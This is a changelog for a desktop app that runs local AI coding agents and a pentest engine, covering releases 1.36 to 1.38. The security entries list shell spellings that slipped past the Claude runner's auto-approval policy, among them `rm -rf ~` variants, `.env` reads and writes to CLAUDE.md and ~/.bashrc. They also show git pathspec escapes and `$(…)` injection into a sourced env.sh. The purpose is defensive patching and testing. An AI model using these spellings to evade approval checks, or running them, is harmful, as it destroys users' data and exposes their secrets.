- `gitStatus` passes `-- .`, so only the authorized folder's changes are listed. The paths stay as porcelain writes them.
- `gitDiff` asks git for the repository's top and the folder's prefix (`rev-parse --show-toplevel --show-prefix`), runs the
  diff at the top, and refuses a `file` that does not start with the prefix. A folder at the top has an empty prefix, so
  nothing changes there.
- Proof: `projeto_em_subpasta_lista_so_a_pasta_e_abre_o_diff`, on a real repository, and `a.txt` added to the fence test.
  Each of the three changes, reverted alone, turns a test red.

## 1.38.8 - Keep the diff the Changes tab opens inside the authorized folder

`gitDiff` checked the folder (`path`) against the fence and handed the page's `file` to git as a pathspec. Inside one
repository a pathspec can leave the folder: with a subfolder authorized, `../a.txt`, an absolute path, `:(top)a.txt` and
`:/a.txt` all returned the diff of a file outside it, content included. `file` must now be a relative path without `..`,
and git runs with `--literal-pathspecs`, so it reads the name as a name. A folder that is a repository's root, the usual
case, sees no difference, because `git status` names its files relative to that root.

- Proof: `diff_nao_sai_da_pasta_autorizada_dentro_do_mesmo_repo`, on a real repository. Without the path check `../a.txt`
  leaks; without `--literal-pathspecs`, `:(top)a.txt` does.

## 1.38.8 - Write env.sh values as single-quoted shell words so a page cannot put a command into the person's shell

"Connect my CLI" (`writeCliConfig`, ADR-026) writes `~/.shvia/env.sh` from three values the page sends: the base, the key
and the model. The person runs that file with `source`. Until now the base and the key went between double quotes, where
`$(…)` and backticks run, and the model went into a comment line that a line break would end. A script running on the
server's origin, the actor ADR-031 names, could put a command into the person's next shell, and the confirmation dialog
showed only the file's path.

- Every value in `env.sh` is a single-quoted shell word, with `'` written as `'\''`.
- A value with a line break or any other control character is refused for all three clients, and nothing is written.
- The dialog names the server and the model as well as the path. The key stays out of it, as before.
- Proof: `o_env_sh_devolve_os_valores_sem_executar_nada` sources the generated file in a real `sh`, with `$(…)`,
  backticks and both kinds of quote in the key and the base. With the old double quotes it fails because the marker
  command ran. `valor_com_quebra_de_linha_nao_e_gravado` fails without the control-character check.

## 1.38.7 - Generate Arch integrity metadata with root ownership

The Debian/Ubuntu packaging path now runs `fpm` under `fakeroot`, so `.MTREE` and
its tar payload both describe `root:root`. Previously, a non-root builder produced
an installable package whose integrity checks reported UID/GID mismatches for
every installed file. The build requires `fakeroot` and skips the Arch package
with installation guidance when it is absent.

A Linux regression packages a small DEB through the real build script as an
ordinary user and checks the archive metadata, integrity records and origin marker.
The native `makepkg` path is unchanged.

## 1.38.6 - Record the zeroize lockfile update

Record the `zeroize` update from 1.9.0 to 1.9.1 in [PR #208](https://github.com/samirhvbr/shvia-desktop/pull/208).
The update is already in the base branch's `src-tauri/Cargo.lock`. This entry and the synchronized
Desktop version fields give that dependency update a release record.

## 1.38.5 - Record the Claude Agent SDK and Vite updates

The Claude runner uses Claude Agent SDK 0.3.319, up from 0.3.314 (#207). The
Desktop build uses Vite 8.3.6, up from 8.3.5 (#206). Both updates were already
on master when this release entry was added.

## 1.38.4 - Add the activity page to the documentation index

`docs/PENTEST/activity.md` came with 1.37.0 and is linked from `docs/funcionalidades.md`, but `docs/README.md`, the index that tells a
reader which document answers which question, did not list it. It is now the first row of the "Controlled assessment" table.

## 1.38.4 - Say what is wrong with the run folder instead of answering an empty activity window

`activity()` took every failure of `saved_run` for "the engine has not made its files yet" and answered an empty window. That is true of one
case, a runs folder with nothing in it, and false of the others: a folder that is missing or not private, an entry that is not a run
directory, a run without its record or with another run's, two runs. For those the page said "no activity yet" for as long as the run
lasted, while the review and the history exports, which read the same folder, refused with a sentence.

- **What changes.** `saved_run_started` is `saved_run` with one difference: an empty runs folder is `Ok(None)`. `saved_run` is built on it
  and answers what it always answered, for the empty folder too, so the review, the resume, the viewer and the exports are unchanged.
  The activity window answers an empty window only for `Ok(None)` and rejects with the folder's own sentence otherwise.
- **A limit.** A run directory that exists without its `run.json` is still a failure ("Execução sem registro durável."). The engine makes
  the directory and writes the record right after (`_persist_run_record`: `mkdir`, then an atomic write), so only a read that lands between
  the two sees it, and the page asks again 6 s later. Counting that as "not yet" would also hide an engine that stopped between the two.
- **Proof.** `an_empty_runs_folder_is_an_empty_window_and_one_that_cannot_be_trusted_is_an_error` (eight folders, with the engine stood in
  for by a script that must not run for the seven that are empty or cannot be trusted; red with the old "any error is an empty window",
  and with an empty folder taken as an error) and `an_empty_runs_folder_is_not_yet_for_a_reader_and_still_not_one_run_for_the_rest` (red with the empty folder taken as an
  error). The existing `recovery_requires_one_matching_durable_run_without_creating_history` passes unchanged.

## 1.38.4 - Wait 30 s before asking the engine for activity again after a call ran out of time

The page asks for the window 6 s after each answer, and a call that ran out of time was followed 6 s later by another one that
unpacked and started the engine again, for as long as the engine kept not answering. After a call that ran out of time, the calls of the
next 30 s now answer the activity sentence at once and start nothing.

- **The number.** 30 s is the page's own pause after repeated failures (`SLOW` in `pentest-activity.js`), chosen so the Desktop and the
  page agree on how long a struggling engine is left alone. It is not a measurement; no Mac was timed.
- **What starts no pause.** A call that failed on its own: an engine that does not know the command answers at once, and the page already
  slows down by itself after three failures.
- **Not changed.** Two reads in flight at once (a page reloaded while the Desktop is still waiting for the engine) are not limited; the page
  asks one at a time.
- **Proof.** `after_a_call_that_ran_out_of_time_the_engine_is_left_alone_until_the_pause_is_over`: the engine is not started inside the
  pause, is read again after it, and a failed call starts none. Red three ways: with the pause never consulted, never started, and
  started by a failure.

## 1.38.4 - Answer an activity call the engine fails with the activity sentence, not the review's

`activity()` ran the engine through the review's bounded helper and passed its failure on as it came: "Revisão indisponível. Encerre a
execução e confira o histórico e se o Desktop está atualizado." An engine that does not know the command exits non-zero, so the page's
"What the agents are doing" section told the person to end the run and check the Desktop, while `docs/PENTEST/activity.md` promised
the activity sentence, the one that names the engine ("Atividade indisponível. Confira se o motor do Pentest está atualizado e tente de
novo."). 1.38.1 pins 1.2.49 for new installs, but a computer that has 1.2.47 keeps it until the person agrees to the install.

- **What changes.** `read_window` asks `review::bounded_call` and answers this module's sentence to a call that failed, ran out of time
  or printed what the page must not get. The review and the history exports keep the helper's own sentence.
- **Proof.** `a_call_the_engine_does_not_answer_gets_the_activity_sentence`, red with the review's sentence; it also reads a correct
  answer through the same path.

## 1.38.4 - Give the activity window the probe's per-platform deadline

`strix activity` ran with a 15 s deadline on every system. The call is the engine's own start, a one-file build that unpacks itself
every time, plus a read of at most 80 rows. The version probe has a deadline for that same start, measured and recorded in
`docs/pentest-compatibility.md`: about 2.6 s per call on Linux, and on one Mac (Apple silicon, 29/10/2026) 15.3 s for the first
start and 5.3 s for the next. 15 s was under that Mac's first start, and the page asks again 6 s after each answer.

- **What changes.** The window uses `compatibility::PROBE_DEADLINE`, 20 s on Linux and 60 s on macOS. It is the same constant, so a
  change to the probe's deadline moves this one too: both are one start of the same engine.
- **Not changed.** The review and the history exports keep their 20 s. This is about the call the page repeats.
- **Proof.** `the_deadline_clears_the_first_start_measured_on_a_mac`, red with the 15 s the call had.
- **Not measured.** `strix activity` itself on a Mac. Its start is the probe's start, but no Mac was timed running this command.

## 1.38.4 - Let an engine call that ran out of time clean up before it is killed

The helper behind the review, the history exports and the activity window (`review::bounded_output`) ended a call that ran out of
time with SIGKILL to its process group at once. The Pentest engine is a one-file build: it unpacks itself into a folder that only
the program that was started removes, and runs its Python in a child, so killing that program outright leaves the folder and the
child behind. The version probe has ended its group gently since 29/10/2026 (`saida_com_prazo_em_grupo`: SIGTERM to the group,
3 s, then SIGKILL); these calls had not.

- **What changes.** `review::bounded_call` is now the helper's body and tells a call that ran out of time from one that failed
  (`Refused::TimedOut`, `Refused::Failed`); `bounded_output` keeps its signature and its answer for the review and the history
  exports. A call that ran out of time, failed or went over the output cap ends the way the probe does. A call that ended by itself
  and handed over its output keeps the SIGKILL sweep of its group.
- **Proof.** Three tests in `code_bridge/pentest/review.rs`, each red without the change: a stand-in for the engine's parent removes
  what it unpacked when it is asked to end (an immediate SIGKILL left it), an engine that ignores the request is still killed once the
  grace is over (after the deadline plus the grace, not after the 3 s of the real grace nor the sleep it was running), and the refusal
  says whether the call ran out of time.
- **Not measured.** What a real one-file engine leaves behind on a Mac after each way of ending. The numbers behind the choice are the
  ones recorded for the probe in `docs/pentest-compatibility.md` (about 2.6 s per call on Linux; on one Mac, 15.3 s the first start
  and 5.3 s the next).

## 1.38.3 - Send the local Anna gateway credential on stdin

The native Code host strips the inherited gateway key from Anna's environment and
writes the initial credential frame before exposing the session to the page.
Packaging and launch require Anna 0.16.2 or newer.


## 1.38.2 - Bind local Pentest runs and recovery to the signed-in account

Verify the current page's account and the grant used to launch the run. Store the
account with recovery and check it on reads, controls, and after native consent.
Close the viewer when the page changes. Older recovery records without an account
remain on disk but are not reattached. The matching Web identity endpoints are required.


## 1.38.1 - Pin the Pentest engine at 1.2.49, the first that answers the agents' activity window

`pentest-engine.json` pinned 1.2.47. It now pins **1.2.49**, the engine build that has the read-only `activity` command 1.37.0's
`pentestActivity()` runs. 1.2.47 has no such command, so every call answered "Atividade indisponível. Confira se o motor do
Pentest está atualizado" and the page's "What the agents are doing" section could never show a row.

- **What 1.2.48 and 1.2.49 change for this Desktop** (the fork's Releases `shvia-v1.2.48` and `shvia-v1.2.49`, Strix 1.7.0 + 64 commits):
  - *`strix activity RUN_DIR` (1.2.49).* It opens the run's transcript read-only and prints one JSON line with the newest rows, or
    the rows after a cursor: what the agents said, the commands they ran and what came back, clipped, with the usual credentials
    masked by the engine before the clip (best effort). This app validates that line and hands it to the page; nothing leaves the
    computer (ADR-048).
  - *The sandbox image moves from `strix-sandbox:1.3.0` to `1.3.1` (1.2.48).* It carries the `libbrotli1` patch for CVE-2026-111497.
    A computer that already has 1.3.0 downloads 1.3.1 on its next run, about 1.4 GB once per computer and platform.
- **The pin.** Release `shvia-v1.2.49`, built on 07/11/2026 with `scripts/build-pentest-local.sh --upload`, one machine each:
  `aarch64-apple-darwin` 95,373,312 bytes, SHA-256 `61dd0eb9…3db9`, and `x86_64-unknown-linux-gnu` 107,637,880 bytes, SHA-256
  `b8cddda6…0a79`. The digests are the ones GitHub's REST API reports for the files on the Release and the ones in its `SHA256SUMS`.
  Both files were downloaded from the Release and their size and SHA-256 compared with the pin; the Linux binary answers
  `--fork-version` with `1.2.49`.
- **No Desktop code changed.** A Mac that has 1.2.47 installed is offered the install of 1.2.49 and decides by its own consent.
  Not measured: a real run with 1.2.49 on a Mac, and the arm64 sandbox image.

## 1.38.0 - Keep the Desktop Code grant when a navigation is canceled

Ignore a navigation completion without a new document load. A canceled
navigation can otherwise invalidate the Code bridge that is still on screen.

## 1.38.0 - Compile the Code account verifier on Windows

The Code owner check uses the same HTTP client, TLS provider, and digest crates
on Windows and Unix. Their locked versions stay the same.

## 1.38.0 - Clear detached local Code agents when the dashboard signs out

Sign-out revokes the current window before the native owner proof finishes,
so a reload followed by logout cannot leave the previous account's detached
agent and snapshot running. A late proof cannot revive that state.

## 1.38.0 - Bind resumed local Code agents to the authenticated account and origin

A different ShvIA account in the same window could inherit an earlier account's
agent, pending approvals and browser snapshot. Each document now proves the owner
of its dashboard Code token to its exact server origin. The shell scopes every agent
operation to that owner, guards queued replies and events by the document nonce and
keeps the resume snapshot in native memory. Reloading as the same account keeps
the agent. Signing out or verifying a different owner clears that window's agents
and snapshot. A renewed PAT is verified before it can reach an existing agent. Deploy the companion Web support before distributing this build.

## 1.37.0 - The page can ask what the local assessment's agents are doing, read from the engine's own files and never sent anywhere

New bridge call `pentestActivity({after?})` (`code_bridge/pentest/activity.rs`). It runs the engine's new read-only
`activity` command (fork 1.2.49) on the run this window owns and answers `{localId, activity: {events, agents, lastId, more}}`:
rows of what the agents said, the commands they ran and what came back, clipped and with the usual credentials masked by the
engine, newest window first and then everything after the cursor. It works for a running and a finished run and needs no control
channel; a run whose engine has not created its files yet answers an empty window.

- **Validated, not forwarded:** the answer is refused as a whole when it is not exactly the contract (schema, row kinds, sizes,
  control characters other than a line break, cursor). A window on another server's authority reads nothing, and an answer is
  dropped if the run was replaced while the engine read.
- **Nothing leaves the computer from here:** no request, no history record, no log line, no file. ADR-048 records the decision,
  including what this app cannot enforce (what the page does with the text) and that the engine's masking is best effort.
- **Why not `runtime.log`:** in `-n` mode the engine prints a startup panel, vulnerability panels and tracebacks; what the agents
  do is in the transcript the viewer reads.
- Tests: five in `activity.rs`, one of them against the real output of the engine command (`activity-v1-fixture.json`); the
  call is in the list of arms that must run off the UI thread. Not covered: a real run on a real computer. Docs:
  `docs/PENTEST/activity.md`, ADR-048, the call in `shim.rs`. Needs the engine 1.2.49 pin (a separate change, after its Release).

## 1.36.6 - Fence the claude-runner's file writes like its reads, so no level writes a secret, an instruction file or outside the project unasked

> **Correction, 1.42.6.** The title says too much. The fence below belongs to the four file-writing tools (`Write`, `Edit`,
> `MultiEdit`, `NotebookEdit`); a `Bash` command is not a write to this policy, so at `auto` `echo PWNED > CLAUDE.md` and
> `echo x >> ~/.bashrc` run with no card, as they did on 1.36.5. `claude-runner/README.md` says what is covered and what is not.

At the `edit` and `auto` levels `decidir()` released every `Write`, `Edit`, `MultiEdit` and `NotebookEdit` before it looked at the
path, so ADR-032's "the fence comes before the shortcut" held for reads only (review of 02/11/2026). Measured end to end with the
real runner and SDK 0.3.314 at `auto`, every card rejected: on master `.env` and `CLAUDE.md` in the project were written with no
card. `~/.bashrc`, `.git/hooks/pre-commit` and `.claude/settings.json` were not, but only because the SDK refused them on its own,
which this policy does not control. With this change all five are `always` cards, nothing is written, and an ordinary file in
the project is still written without a card.

- A write goes through `cercaDoCaminho()`, the fence a read already had (`~` expanded, symlinks followed, the secret denylist on
  the requested and the real path). A protected path asks as `always`.
- Agent instruction files (`ANNA.md`, `AGENTS.md`, `CLAUDE.md`, `CLAUDE.local.md`, the list in `anna` 0.15.4) and Claude Code's
  `.claude/settings.json` and `settings.local.json`, whose hooks run commands, ask as `always`, by name or by a link's target.
- A write outside the project asks as `always`, not the read's `confirm`: `anna` refuses such a write outright, and this policy
  never denies, so the nearest it comes is a card the page approves neither in Auto, nor under "Confiar neste projeto".
- A read outside the project that the card shows as a path inside it (a committed symlink, `dados -> /etc`) is `always` now; as
  `confirm` the page's check read `dados/passwd` as inside and its Auto mode approved the card by itself.

`politica.test.mjs` holds the writes at the three levels and the symlink cases (a write through a link out of the project, a
link named otherwise that leads to `CLAUDE.md`); run against master's `politica.mjs` both tests fail. ADR-032 has a dated note,
and `claude-runner/README.md` describes the levels as they are now.

## 1.36.6 - Read the claude-runner's shell commands the way the shell runs them before the auto level lets one through

> **Correction, 1.42.6.** This reading let through lines that 1.36.5 asked about, and its tests could not see it because they
> only proved the new spellings: a substitution with a space in a word (`X=$(echo a b) rm -rf V`, `rm -r$(echo f) V`), a `<<` the
> shell does not read as a here-document (after a `#`, inside `${…}` or `((…))`, or the second `<` of a `<<<`), and a pipe into a
> shell other than `sh` and `bash` (`cat <<EOF | zsh`). The entries of 1.42.6 close them and add the comparison with 1.36.5 that
> would have caught them.

The 02/11/2026 review measured, with `decidir()` itself, that the `auto` level released commands its destructive, network and
secret checks were written to catch, because `claude-runner/politica.mjs` read their words differently from the shell. Measured
again on master 1.36.5, 24 of 25 such lines were `allow`, so no card was emitted at all: `echo "$(rm -rf ~)"`, `env -i rm -rf ~`,
`xargs -r rm -rf`, `timeout 5 rm -rf ~`, `r\m -rf ~`, `rm.exe -rf ~`, `if true; then rm -rf ~; fi`, `echo \" ; rm -rf ~`,
`cat .e\nv`, `echo "$(cat .env)"`, `timeout 9 curl https://x`, `X=rm; $X -rf ~`, `$'\x72m' -rf ~` and others. Each is now an
`always` card, which the page never approves by itself.

- `$(…)` and backticks are split as scripts of their own inside double quotes too, where the shell runs them.
- Backslashes are resolved as the shell resolves them, in the splitter and in the tokenizer: an escaped character is never a
  quote or a separator, `r\m` is `rm`, and inside double quotes only `$`, a backtick, `"`, `\` and a newline are escaped.
- The single option table shared by the "transparent prefixes" is gone: it was `sudo`'s, and in `env -i` and `xargs -r` the
  option took `rm` as its value. Every word after a command that starts another command (`sudo`, `env`, `xargs`, `timeout`,
  `nice`, `find -exec`, `su -c`, `watch`, …) is judged as the command it may start, which errs toward a card.
- The shell's keywords (`if`, `then`, `do`, `!`, `{`) are skipped, and `.exe` is dropped from a command name (Git Bash on Windows).
- `sintaxeIlegivel()` sends a line to an `always` card when its command name is decided at run time (a variable, a substitution,
  a glob) or it uses `$'…'`, whose escapes are not decoded here.
- Here-documents are read: a body is text, judged as a script only when a shell owns it (`bash <<EOF`), and only its `$(…)` when
  its word is unquoted. Before, every body line was split as a command, so `cat > f <<EOF` with a line starting "curl" asked as
  network egress, and the commit message Claude Code writes as `git commit -m "$(cat <<'EOF' … EOF)"` would have once
  substitutions in quotes were read. 45 ordinary commands of the shapes Claude Code writes stay automatic (44 did on master).

Two tests in `politica.test.mjs` hold both sides: the measured spellings ask as `always`, and the ordinary shapes stay `allow`.
Run against master's `politica.mjs`, both fail. A program that builds its own action at run time (`python3 -c …`) is still not
seen; the README says so.

## 1.36.5 - Refuse a Pentest engine file that is not a program before the Mac shell can run it

`probe` in `code_bridge/pentest/compatibility.rs` now reads the first bytes of the engine it is about to start and refuses a
file that is neither ELF, Mach-O (thin or universal) nor a `#!` script with ENOEXEC, which the About dialog and the
engine install already word as "formato de arquivo inválido". On Linux the kernel refused such a file that way already. On
macOS it did not: Apple's `posix_spawnp` takes ENOEXEC as "a shell script with no `#!`" and runs the file again through
/bin/sh, so a header-less file was executed line by line by the shell and the refusal read "saiu com erro 127: … not: command
not found". That is why `the_file_must_also_start_and_say_the_pinned_version_before_it_is_used` failed on the macOS job of
`plataformas.yml` from #193 to #196 and on #197. The install still never moved such a file into place; now it is never run,
and the cause reads the same on both systems. A file we may not execute keeps the system's EACCES, and a program found on PATH
is not inspected. Two new tests prove a non-program is refused without the shell reading it (a marker file it would have
created stays absent) and that each accepted header passes.

## 1.36.4 - Refuse to package an anna older than 0.16.0, the engine that asks for a new key on a 401

`scripts/stage-anna.mjs` raises `ANNA_MINIMO` from 0.15.10 to 0.16.0. The page hands the engine a 12-hour Code token at spawn,
and this app keeps an agent alive across project switches and pauses: on 06/11/2026 the owner's autonomous Run paused at 19:57,
resumed at 07:51 with that token expired, got a 401 and ended. 0.16.0 (shvia-code #24) emits `credential_expired`, takes
`{"type":"credential"}` on stdin and repeats the request once with the new key; the page answers it (shvia-web #686). With an
older engine only the page's renewal before a turn protects a run, and a 401 in the middle of a long turn still ends it.
`scripts/prova-empacota-sem-anna.mjs` now refuses 0.15.11 and stages 0.16.0; `docs/build.md` names the new floor.

## 1.36.3 - Refuse to package an anna older than 0.15.10, the engine that waits the backoff when the gateway says 0

`scripts/stage-anna.mjs` raises `ANNA_MINIMO` from 0.15.8 to 0.15.10. The gateway throttles `/code/chat` per account, every
open agent together, and Laravel answers `Retry-After: 0` in the last second of its window; up to 0.15.9 `anna` took it as given
and sent its four retries in the same second. This app parks a working agent when the person switches project, so two agents on
one account is its normal case: on 05/11/2026 the owner's Run on MiniMax stopped at its first iteration that way, with "nova
tentativa em 0 s (4 de 4)". 0.15.10 (shvia-code #21) waits the 2, 4, 8, 16 s backoff or the gateway's `Retry-After`, whichever is
longer. `scripts/prova-empacota-sem-anna.mjs` now refuses 0.15.9 and stages 0.15.10; `docs/build.md` names the new floor.

## 1.36.2 - Say in the Claude-engine diagnosis that the app installs a missing runner by itself

Section 2 of `docs/code/MOTOR-CLAUDE-DIAGNOSTICO.md` still read "the runner is not bundled … absence is an optional install that
was never done", from before 1.13.0. A dated note above it says what is current: the app installs a missing runner at start when
Node 18+ is present (ADR-040, `SHVIA_RUNNERS_AUTO=0` turns it off) and updates an older one at every start (ADR-036), so the message
now usually means no Node, the switch off or a failed install; and `externalBin` lists the Pentest engine and `traffic-capture`
beside `anna` on Linux and macOS. The original paragraphs keep their date.

## 1.36.2 - Mark where PRODUCT.md's synthesis is older than the brand and architecture decisions

`PRODUCT.md`, the Impeccable skill's product source, still described the azure `#34B3EC` ShvIA/Blue3 identity, "zero UI
reescrita" and a client with "no secrets". A note at its top, in English, names the three divergences and the documents that
win: Shield (`brand/README.md`; SHVIA-WEB's `--azure` token is `#2350E6` as read on 2026-11-05), ADR-035 for desktop-only
screens, and the persistence table and ADR-047 for local state and the account model key. The Portuguese body is unchanged.

## 1.36.2 - Describe the project's Claude Code settings as `settings.json` has them

`.claude/README.md` still said that the deny-list blocks `.env` reads, `rm -rf`, `git push --force`, `git reset --hard`,
`git clean -fd` and `curl|sh`. Since 1.6.55 deny holds only the key-file reads and `rm -rf` and `curl`/`wget | sh` ask. It now
lists the deny and ask lists as they are, the Impeccable `PostToolUse` hook, `launch.json`, `prompts/` and `skills/`, and the
stack line no longer announces the Python sidecar planned for F2, which was never built.

## 1.36.2 - Complete the codex-runner's file table and point it at the external sandbox mode

- The layout table of `codex-runner/README.md` now lists `plataforma.mjs` (which `codex` to start on each OS), `uso.mjs` (plan
  limits), `install.ps1` and the test files `npm run prova:politica` runs, and names the flags `codex-runner.mjs` handles.
- A short section points to the external sandbox mode of 1.28.0 (`SHVIA_CODEX_SANDBOX_EXTERNO`), whose contract lives in
  `docs/code/MOTOR-CODEX-20260909.md` and which the README did not mention.
- The comparison with the Claude runner cited `politica.mjs:130-150`, lines that now hold other functions; it names `decidir()`.

## 1.36.2 - Document the claude-runner's approval levels, plan turns and command-line flags

`claude-runner/README.md` described one behaviour ("reads run, everything else becomes a card"), which is the `manual` level only.
A new section, in English, says what `--aprovacao manual|edit|auto` changes and what asks at every level, as `decidir()` in
`politica.mjs` decides it; that a plan turn denies every non-read tool before the level is consulted (`decidirNoPlano`); and what
`--version`, `--modelos`, `--uso`, `--model`, `--effort` and `--cwd` do. The command checks are described as the pattern checks
they are, with the functions and their tests as the exact contract. The account is the desktop's choice, through the profile's
variable, not a flag.

## 1.36.2 - Map the capabilities added since 1.29.0 in the current-state documents

The capability map, the READMEs and the architecture still described the 2026-10-15 baseline (1.29.0). Seven minors later,
IPv4 Search (1.31.0), packet capture (1.32.1), the Pentest engine's distribution (1.32.0, 1.33.0), its run lifecycle
(1.34.0–1.35.7), the About dialog's version rows (1.32.2–1.35.10) and the account model key (1.36.0) were documented only in
their own pages and `docs/funcionalidades.md`.

- `docs/project-state.md`: new rows for those capabilities and for IPv4 Search and capture in the platform table; the `recursos`
  flags the shim declares today; the local state those features keep. The header names its baseline and leaves "the current
  version" to `version.md`.
- `README.md`: the review line, a Network tools and a version-diagnostics row, the assessment row, the Windows and Linux platform
  limits, and the capture crate and engine pin in the repository table.
- `docs/README.md`: indexes `code/IPV4-SEARCH.md`, `PENTEST/auto-resume.md` and `PENTEST/keep-awake.md`, which were not
  listed, under a new Network tools table; names the archived fork's real tag.
- `docs/arquitetura.md`: the layers diagram, the bridge-file table (`ipv4_search.rs`, `traffic.rs`, every `pentest/` module),
  a Network tools section and five persistence rows (`tray.json`, the installed engine, the capture file, the account key).
- `docs/funcionalidades.md`: one entry for 1.35.1–1.35.7 (keep-awake, the page's facts, the control channel's owner, engine
  1.2.47).
- `docs/documentation-review-20261015.md` and `README_br.md`: a note at the top saying what is dated and where the current text
  is. The Portuguese README is not retranslated; its note, in English, names what it lacks.

## 1.36.2 - Bring the build guide's options, version carriers and CI gate list in line with the scripts

- `docs/build.md`, TL;DR: the `build-local.sh` options now include `--no-traffic`, `-f`, `--dest`, `--base-url` and
  `--transicao-de-chave`, as its argument loop reads them.
- `docs/build.md`, "Versão": the six carriers by name, `claude-runner/package.json` included (it was missing), the pre-commit
  guard, and that `codex-runner/package.json` keeps its own version.
- `docs/build.md`, CI: `ci.yml` also runs `prova:bootstrap`, `prova:pentest`, `prova:motor-no-mac`, the capture sidecar
  crate's tests and Clippy, and `cargo-deny` on that crate's own lock file; the macOS job of `plataformas.yml` builds and tests
  the capture sidecar too. Stand-ins are written for all three sidecars.
- `docs/arquitetura.md`, "Build & empacotamento": the carriers point to `docs/build.md`, the Arch package is listed with the
  Linux targets, and a bullet names the capture sidecar and the Pentest engine beside `anna`.

## 1.36.2 - Name every sidecar a local Rust check or `tauri dev` has to stage first

`tauri.linux.conf.json` and `tauri.macos.conf.json` declare three sidecars (`anna`, `pentest`, `traffic-capture`), and the
Tauri build script refuses to run while any declared file is missing; CI writes inert stand-ins for all three. The developer
instructions named only `anna` and the engine, so a Linux or macOS `cargo test` from a clean clone stopped on the capture
sidecar, and on macOS `npm run pentest:stage` stages nothing by default.

- `CLAUDE.md` and `AGENTS.md` (mirrored), `docs/build.md` ("Local verification before packaging") and `README.md` ("Develop
  from source") now list `npm run traffic-capture:stage` (Linux needs `libpcap-dev`), and say that on macOS the engine needs
  `SHVIA_BUNDLE_PENTEST_ON_MAC=1 npm run pentest:stage` or a `TAURI_CONFIG` `externalBin` override.
- `README.md` says what the empty `externalBin` override leaves at runtime: an installed `anna`, an engine the app installed,
  and, in a debug build only, a capture sidecar built in `src-tauri/traffic-capture/target/release` (`code_bridge/traffic.rs`).

## 1.36.2 - Say that a Mac build installs the Pentest engine on first use instead of carrying it

Since 1.33.0 (ADR-046) a default Mac build does not bundle the engine, and the app prefers a verified copy it installed itself
over a bundled one. Five current documents still said the installer carries it "on Linux and macOS" or that the copy beside
the executable is "the only one run":

- `README.md`: the develop-from-source paragraph and the macOS platform row (which also says the published Mac builds were
  Apple Silicon only as of release 1.35.2, as `docs/build.md` records).
- `docs/build.md`: the packaging table row and "Where it lands", which now gives the lookup order (installed, then bundled,
  never PATH) and what Help → About shows since 1.35.10.
- `docs/arquitetura.md` (review note), `docs/project-state.md` (opening paragraph) and `docs/PENTEST/authorization.md`
  (opening paragraph).
- `docs/funcionalidades.md`: the 1.32.0 "Resolution" bullet is marked as superseded in part by 1.33.0.

## 1.36.2 - Link ADRs by the full heading anchor GitHub generates, not a short one it does not

First commit of the 2026-11-05 documentation review (baseline `origin/master` 2dcc057, 1.36.0). The version is 1.36.2
because the open PR #194 already claims 1.36.1. Only Markdown and the version carriers change in this review.

- Fifteen links pointed at `#adr-001`, `#adr-019`, `#adr-022`, `#adr-026`, `#adr-034` and similar short anchors. GitHub builds a
  heading's anchor from its whole text, so none of them existed and each landed at the top of `decisoes.md`. They now use the
  full slug, the form the other links in the register already used: `docs/decisoes.md` (12), `docs/funcionalidades.md`,
  `docs/code/CONTAS-CLAUDE.md` and `docs/code/RUN-20260910.md` (one each).
- `docs/decisoes.md` says how to link an ADR and records that ADR-024 and ADR-025 were each used for two decisions. They keep
  their numbers because commits and documents already cite them.

## 1.36.1 - Refuse to package an anna older than 0.15.8, the engine where a late approval no longer decides the next gate

`scripts/stage-anna.mjs` stops the build when the `anna` it would bundle is below `ANNA_MINIMO`. The floor was 0.13.6, and Desktop 1.36.0 went out for Linux with **anna 0.15.3**, read from `usr/bin/anna` in the `ShvIA_1.36.0_amd64.deb` the update server serves (SHA-256 `da1d037b…`). That was the `anna` on the build machine's PATH; SHVIA-CODE was at 0.15.8.

- **The floor is now 0.15.8** (SHVIA-CODE `99999cb`). Since 0.14.0 one reader thread queues the host's lines and a `cancel` closes a pending gate. An approval sent for that gate a moment too late stayed in the queue, and the next gate, another command, took it as its own: a command the person never saw would run. 0.15.8 ignores a decision whose `id` is not the waiting gate's.
- **Why it is this app's floor.** The Desktop forwards the page's decision lines to the engine as they are, `id` included (`code_bridge/sessao.rs`), and keeps open gates across a reload and while the page is in the background, which is where a decision arrives late.
- **Carried with it:** 0.15.4 asks before writing an instruction file even with session approval, and 0.15.7 refuses to overwrite a file the model has not seen as it is now.
- **What a build machine needs:** the current `anna` (`SHVIA-CODE/install.sh`, or `cargo build --release --locked` and `--anna <path>`). With an older one the build stops and says so.
- **Proof.** `prova:sem-anna` case 1c: 0.15.7 refused and nothing staged, 0.15.8 staged; against the 0.13.6 floor the first case fails. The real `stage-anna.mjs` refuses this machine's `anna` 0.15.3.
- `docs/build.md` names the new floor.

## 1.36.0 - The Pentest model key can come from the SHVIA account

PT-31, option B chosen by the owner on 30/10/2026 ("a chave já existe na sessão web"): instead of a key in a file on this computer
(`~/.strix/cli-config.json`), a Pentest authorization can say that the key paying for the approved model is the person's own key for
that provider, stored in their SHVIA account. This is the Desktop half. The engine half is 1.2.47 (pinned since 1.35.7) and the server
half is deployed with its switch off (shvia-web #645 and #650). Nothing changes for anyone until the server's switch is turned on and
the page offers the option; a grant that is not an account grant takes exactly the path it took before.

Documented in the same commit: [ADR-047](docs/decisoes.md), a new section of `docs/PENTEST/authorization.md`, `auto-resume.md`,
`pentest-compatibility.md`, `funcionalidades.md`, and a standing rule in `CLAUDE.md` and `AGENTS.md`.

- **When it asks the server** (`credential.rs`): `check` before the dialog, so a missing key is told before the person agrees to
  anything and nothing is handed over; `start` once, after the consent and as late as possible (before the run state is locked, so the
  page's status polls never wait on a request); `resume` at every resume, by hand or by itself, because the process that held the last
  key is gone. Never for a retest, which calls no model.
- **What it accepts back**: a body of at most 4 KiB, unknown fields refused (the server cannot name an environment variable), the
  same provider and model the engine approved, no `api_base`, and a key of printable ASCII without whitespace, 8 to 512 characters,
  never trimmed into shape. The consent dialog shows an account grant as one (the engine's `credential` and `credentials` must agree),
  never as "your local credentials".
- **Where the key goes**: one variable the app names, `STRIX_RUN_LLM_API_KEY` (not `LLM_API_KEY`: the engine copies every aliased
  variable into the person's config file), in the environment of that one child, after the person's own model connection is removed from it
  (the engine's aliases for it, and the key and base variables LiteLLM reads for each provider an account key can pay for; a closed
  list and not "every `*_API_KEY`", because the engine reads the web-search keys, Postman and the dedupe model from the same
  environment). Every other use of the engine has the variable removed. The
  app's copy is wiped right after the spawn; the type cannot be printed, cloned or serialized, and no struct written to disk has a field for it.
- **No fallback**: every refusal, timeout, redirect or malformed answer ends the start with `E_ACCOUNT_KEY_MISSING`,
